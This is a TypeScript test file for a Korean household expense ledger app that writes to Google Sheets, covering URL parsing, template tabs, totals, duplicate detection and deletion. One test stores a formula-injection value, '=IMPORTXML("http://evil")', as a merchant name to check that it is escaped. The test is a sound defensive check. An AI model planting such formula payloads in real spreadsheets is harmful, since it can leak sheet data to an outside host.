import { describe, expect, it } from "vite-plus/test";
import { DEFAULT_CATEGORIES } from "../src/core/categories.ts";
import { InvalidSheetUrl, SheetError } from "../src/core/google.ts";
import { LEDGER_COLUMNS, ledgerRowFromDraft, parseDraft } from "../src/core/models.ts";
import {
	ALT_LEDGER_TAB,
	CATEGORY_TAB,
	ensureTemplate,
	LEDGER_TAB,
	LedgerSheet,
	parseSheetId,
	SheetTemplateConflict,
} from "../src/core/sheets.ts";
import { FakeSheetsApi } from "./fakeSheetsApi.ts";

const ID = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
const DAY = "2025-11-30";
const AT = "2025-11-30 18:05";

function row(
	o: {
		payer?: string;
		amount?: number;
		day?: string;
		merchant?: string;
		category?: string;
		evidence?: string;
	} = {},
) {
	const {
		payer = "웅이",
		amount = 10000,
		day = DAY,
		merchant = "맥도날드",
		category = "외식",
		evidence = "10,000원 일시불",
	} = o;
	const draft = parseDraft({
		is_expense: true,
		date: day,
		merchant,
		amount: Math.abs(amount),
		payment_method: "card",
		card_issuer: "삼성",
		card_last4: "1234",
		category,
		evidence: { amount: evidence },
	});
	return ledgerRowFromDraft(draft, {
		payer,
		enteredBy: payer,
		enteredAt: AT,
		asNegative: amount < 0,
	});
}

async function linked() {
	const api = new FakeSheetsApi({ 시트1: [] });
	const result = await ensureTemplate(api, ID);
	return { api, sheet: new LedgerSheet(api, ID, result.ledgerTab) };
}

describe("시트 주소 (FR-03)", () => {
	it.each([
		`https://docs.google.com/spreadsheets/d/${ID}/edit#gid=0`,
		`https://docs.google.com/spreadsheets/d/${ID}/edit?usp=sharing`,
		`  ${ID}  `,
	])("%s", (text) => expect(parseSheetId(text)).toBe(ID));
	it.each(["", "https://google.com", "가계부 시트야"])("잘못된 주소 %j", (text) =>
		expect(() => parseSheetId(text)).toThrow(InvalidSheetUrl),
	);
});

describe("템플릿 (FR-04, FR-05)", () => {
	it("새 시트에 분류표·지출내역 탭, 기존 탭은 그대로", async () => {
		const api = new FakeSheetsApi({ 시트1: [] });
		const result = await ensureTemplate(api, ID);
		expect(result).toEqual({ ledgerTab: LEDGER_TAB, createdTabs: [CATEGORY_TAB, LEDGER_TAB] });
		expect(api.titles()).toEqual(["시트1", CATEGORY_TAB, LEDGER_TAB]);
		expect(api.tab(LEDGER_TAB).grid[0]).toEqual([...LEDGER_COLUMNS]);
		expect(api.tab(CATEGORY_TAB).grid).toEqual([["분류"], ...DEFAULT_CATEGORIES.map((c) => [c])]);
		const json = JSON.stringify(api.requests);
		expect(json).toContain('"frozenRowCount":1');
		expect(json).toContain('"pattern":"#,##0"');
		expect(json).toContain('"pattern":"yyyy-mm-dd"');
		expect(json).toContain(`"userEnteredValue":"='${CATEGORY_TAB}'!A2:A"`);
		expect(json).toContain('"strict":false');
	});
	it("두 번 해도 그대로", async () => {
		const api = new FakeSheetsApi({ 시트1: [] });
		await ensureTemplate(api, ID);
		expect(await ensureTemplate(api, ID)).toEqual({ ledgerTab: LEDGER_TAB, createdTabs: [] });
	});
	it("기존 분류표 탭은 건드리지 않음", async () => {
		const api = new FakeSheetsApi({ [CATEGORY_TAB]: [["분류"], ["반려동물"], ["외식"]] });
		await ensureTemplate(api, ID);
		expect(api.tab(CATEGORY_TAB).grid).toEqual([["분류"], ["반려동물"], ["외식"]]);
	});
	it("빈 지출내역 탭에는 헤더를 씀", async () => {
		const api = new FakeSheetsApi({ [LEDGER_TAB]: [] });
		expect((await ensureTemplate(api, ID)).ledgerTab).toBe(LEDGER_TAB);
		expect(api.tab(LEDGER_TAB).grid[0]).toEqual([...LEDGER_COLUMNS]);
	});
	it("형식이 다른 지출내역 탭은 그대로 두고 같이장부 탭 사용", async () => {
		const theirs = [
			["날짜", "내용", "금액"],
			["2025-11-01", "마트", "30000"],
		];
		const api = new FakeSheetsApi({ [LEDGER_TAB]: theirs });
		expect((await ensureTemplate(api, ID)).ledgerTab).toBe(ALT_LEDGER_TAB);
		expect(api.tab(LEDGER_TAB).grid).toEqual(theirs);
		expect(api.tab(ALT_LEDGER_TAB).grid[0]).toEqual([...LEDGER_COLUMNS]);
	});
	it("두 탭 모두 다른 내용이면 충돌", async () => {
		const api = new FakeSheetsApi({ [LEDGER_TAB]: [["a"]], [ALT_LEDGER_TAB]: [["b"]] });
		await expect(ensureTemplate(api, ID)).rejects.toThrow(SheetTemplateConflict);
	});
});

describe("분류표 (FR-09)", () => {
	it("분류표 탭에서 읽음", async () => {
		const api = new FakeSheetsApi({
			[CATEGORY_TAB]: [["분류"], ["외식"], [""], ["반려동물"], ["외식"]],
		});
		expect(await new LedgerSheet(api, ID).categories()).toEqual(["외식", "반려동물"]);
	});
	it("비었으면 기본 분류표", async () => {
		expect(
			await new LedgerSheet(new FakeSheetsApi({ [CATEGORY_TAB]: [["분류"]] }), ID).categories(),
		).toEqual([...DEFAULT_CATEGORIES]);
	});
});

describe("기록·합계 (FR-14, FR-15)", () => {
	it("줄 번호를 돌려주고 다시 읽음", async () => {
		const { sheet } = await linked();
		expect(await sheet.append(row())).toBe(2);
		expect(
			await sheet.append(
				row({ payer: "별이", amount: 7800, merchant: "행복마트", category: "장보기" }),
			),
		).toBe(3);
		expect(
			(await sheet.records()).map((r) => [r.rowNumber, r.payer, r.amount, r.category]),
		).toEqual([
			[2, "웅이", 10000, "외식"],
			[3, "별이", 7800, "장보기"],
		]);
	});
	it("결제자별 합계, 취소 반영, 다른 날 제외", async () => {
		const { sheet } = await linked();
		for (const r of [
			row({ payer: "웅이", amount: 10000 }),
			row({ payer: "별이", amount: 7800 }),
			row({ payer: "웅이", amount: 32000, merchant: "쿠팡" }),
			row({ payer: "웅이", amount: -32000, merchant: "쿠팡" }),
			row({ payer: "별이", amount: 8500, day: "2025-11-29" }),
		])
			await sheet.append(r);
		expect(await sheet.dailyTotal(DAY)).toEqual({
			day: DAY,
			total: 17800,
			byPayer: { 웅이: 10000, 별이: 7800 },
			count: 4,
		});
	});
	it("손으로 쓴 줄도 읽고 메모 줄은 건너뜀", async () => {
		const api = new FakeSheetsApi({
			[LEDGER_TAB]: [
				[...LEDGER_COLUMNS],
				["2025. 11. 30", "웅이", "현금", "붕어빵", "외식", "₩3,000", "", "", "웅이"],
				["메모: 이번 달 아껴 쓰기"],
				["2025-11-30", "별이", "현금", "우유", "장보기", "2800"],
			],
		});
		const sheet = new LedgerSheet(api, ID);
		expect((await sheet.records()).map((r) => [r.rowNumber, r.amount])).toEqual([
			[2, 3000],
			[4, 2800],
		]);
		expect((await sheet.dailyTotal(DAY)).total).toBe(5800);
	});
	it("수식처럼 보이는 글자는 실행되지 않게", async () => {
		const { api, sheet } = await linked();
		await sheet.append(row({ merchant: '=IMPORTXML("http://evil")', evidence: "+1 메모" }));
		const stored = api.tab(LEDGER_TAB).grid[1];
		expect(stored[3].startsWith("'=")).toBe(true);
		expect(stored[6].startsWith("'+")).toBe(true);
	});
});

describe("날짜 일련번호 (서식 없는 줄)", () => {
	it("시트 날짜 일련번호도 날짜로 읽음: 46362 = 2026-12-06", async () => {
		const api = new FakeSheetsApi({
			[LEDGER_TAB]: [
				[...LEDGER_COLUMNS],
				["46362", "웅이", "카드", "가게", "외식", "11900", "", "46362.71944", "웅이"],
				["46362", "별이", "현금", "가게", "장보기", "15970", "", "46362.72083", "별이"],
				["12345", "메모 아님", "", "", "", "1000"], // 범위 밖 숫자는 날짜로 보지 않음
			],
		});
		const total = await new LedgerSheet(api, ID).dailyTotal("2026-12-06");
		expect(total).toEqual({
			day: "2026-12-06",
			total: 27870,
			byPayer: { 웅이: 11900, 별이: 15970 },
			count: 2,
		});
	});
	it("기존 지출내역 탭을 다시 연결하면 날짜·금액 표시 형식을 다시 적용", async () => {
		const api = new FakeSheetsApi({ [LEDGER_TAB]: [[...LEDGER_COLUMNS]] });
		await ensureTemplate(api, ID);
		const json = JSON.stringify(api.requests);
		expect(json).toContain('"pattern":"yyyy-mm-dd"');
		expect(json).toContain('"pattern":"#,##0"');
		expect(json).not.toContain("setDataValidation"); // 형식만, 드롭다운 등은 건드리지 않음
	});
});

describe("중복 후보·삭제 (EX-05, EX-06)", () => {
	it("같은 날짜·같은 금액이면 가맹점이 달라도 후보", async () => {
		const { sheet } = await linked();
		for (const r of [
			row({ payer: "웅이", amount: 10000, merchant: "맥도날드" }),
			row({ payer: "별이", amount: 10000, merchant: "맥날" }),
			row({ payer: "별이", amount: 9000 }),
			row({ payer: "별이", amount: 10000, day: "2025-11-29" }),
		])
			await sheet.append(r);
		expect((await sheet.similar(DAY, 10000)).map((r) => [r.payer, r.merchantItems])).toEqual([
			["웅이", "맥도날드"],
			["별이", "맥날"],
		]);
	});
	it("맞는 줄을 지움", async () => {
		const { sheet } = await linked();
		await sheet.append(row({ amount: 10000 }));
		await sheet.append(row({ amount: 32000, merchant: "쿠팡" }));
		await sheet.delete((await sheet.similar(DAY, 32000))[0]);
		expect((await sheet.records()).map((r) => r.amount)).toEqual([10000]);
	});
	it("그사이 시트가 바뀌었으면 지우지 않음", async () => {
		const { api, sheet } = await linked();
		await sheet.append(row({ amount: 10000 }));
		await sheet.append(row({ amount: 32000, merchant: "쿠팡" }));
		const target = (await sheet.similar(DAY, 32000))[0];
		api.tab(LEDGER_TAB).grid.splice(1, 1); // 부부가 첫 기록을 지움 → 줄 번호가 밀림
		await expect(sheet.delete(target)).rejects.toThrow(SheetError);
		expect((await sheet.records()).map((r) => r.amount)).toEqual([32000]);
	});
});
